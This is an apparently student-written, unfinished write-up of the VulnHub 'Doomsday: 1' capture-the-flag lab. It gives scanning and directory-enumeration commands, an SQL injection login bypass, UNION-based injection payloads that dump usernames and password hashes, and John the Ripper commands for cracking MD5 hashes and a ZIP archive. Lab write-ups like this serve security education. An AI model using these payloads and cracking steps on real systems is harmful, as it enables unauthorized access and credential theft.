# Doomsday: 1 — VulnHub CTF Writeup

## Name and Class
Han — [fill in your class/course here]

## Target
Target 1: 192.168.56.105 (Doomsday CTF Control Server)
Target 2: 192.168.56.107 (Doomsday CTF Doomsday Server, firewalled from host)
Platform: VirtualBox, Host-only Network
Attacker machine: Kali Linux (192.168.56.102)

## Methodology
Nmap for port scanning and service enumeration, Gobuster for directory enumeration, manual testing for SQL Injection, John the Ripper for password cracking (MD5 hashes and ZIP archive), and web source code analysis.

## Step 1: Reconnaissance
Ran ping and nmap to confirm the target was alive and to find open ports.

Command:
`nmap -sC -sV -p- 192.168.56.105`

Result: Port 22 (SSH, OpenSSH 7.9p1), Port 80 (HTTP, Apache 2.4.38), Port 110 (POP3), Port 30109 (unknown service, response "Verison Out Of Date")

[Insert nmap screenshot here]

## Step 2: Web Enumeration
Visited http://192.168.56.105 and checked the page source. Found a /resources/ folder containing countdown.js, FONT.otf, LED.ttf. The countdown timer is client-side only (no server-side validation).

Ran Gobuster to find hidden directories:
`gobuster dir -u http://192.168.56.105 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html`

Result: /login, /phpmyadmin, /flag.php, /resources discovered.

[Insert gobuster screenshot here]

## Step 3: SQL Injection on Login Form
The login form at /login/ was vulnerable to SQL Injection. Using the payload admin' OR '1'='1 in the Username field successfully bypassed authentication and logged in as Administrator.

[Insert login SQLi screenshot here]

## Step 4: UNION-based SQL Injection to Extract Data
The "Query Email" function on the Administrator account was vulnerable to UNION-based SQL Injection. Used the payload admin' UNION SELECT 1-- - to confirm the query had 1 column.

Extracted database name:
`admin' UNION SELECT database()-- -`
Result: users

Extracted table name:
`admin' UNION SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema='users'-- -`
Result: users

Extracted columns:
`admin' UNION SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users'-- -`
Result: USER, CURRENT_CONNECTIONS, TOTAL_CONNECTIONS, username, password, accountType, email

Extracted all usernames and password hashes:
`admin' UNION SELECT group_concat(username,0x3a,password SEPARATOR 0x0a) FROM users-- -`

[Insert each SQLi step screenshot here]

## Step 5: Password Cracking
Used John the Ripper with the rockyou.txt wordlist to crack the MD5 hashes obtained.

Command:
`john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt all_hashes.txt`

Result: Password for user robert was successfully cracked as "dexter".

[Insert john screenshot here]

## Step 6: Accessing Web Login with Valid Credentials
Logged into /login/ using username robert and password dexter. Successfully logged in as a Software Engineer with access to download the "Stheno Development Package" (SthenoDev.zip).

[Insert screenshot here]

## Step 7: Password-Protected ZIP Cracking
The file SthenoDev.zip was password-protected. Used zip2john and John the Ripper to crack the password.

Command:
`zip2john SthenoDev.zip > ziphash.txt`
`john --wordlist=/usr/share/wordlists/rockyou.txt ziphash.txt`

[Insert screenshot here, fill in the password once found]

## [Next steps: not yet completed, to be updated]

## Flag
[Fill in once obtained]

## Limitations and Analysis
[Fill in reflection: challenges faced, e.g. VM hanging when using hashcat, had to switch to John the Ripper]
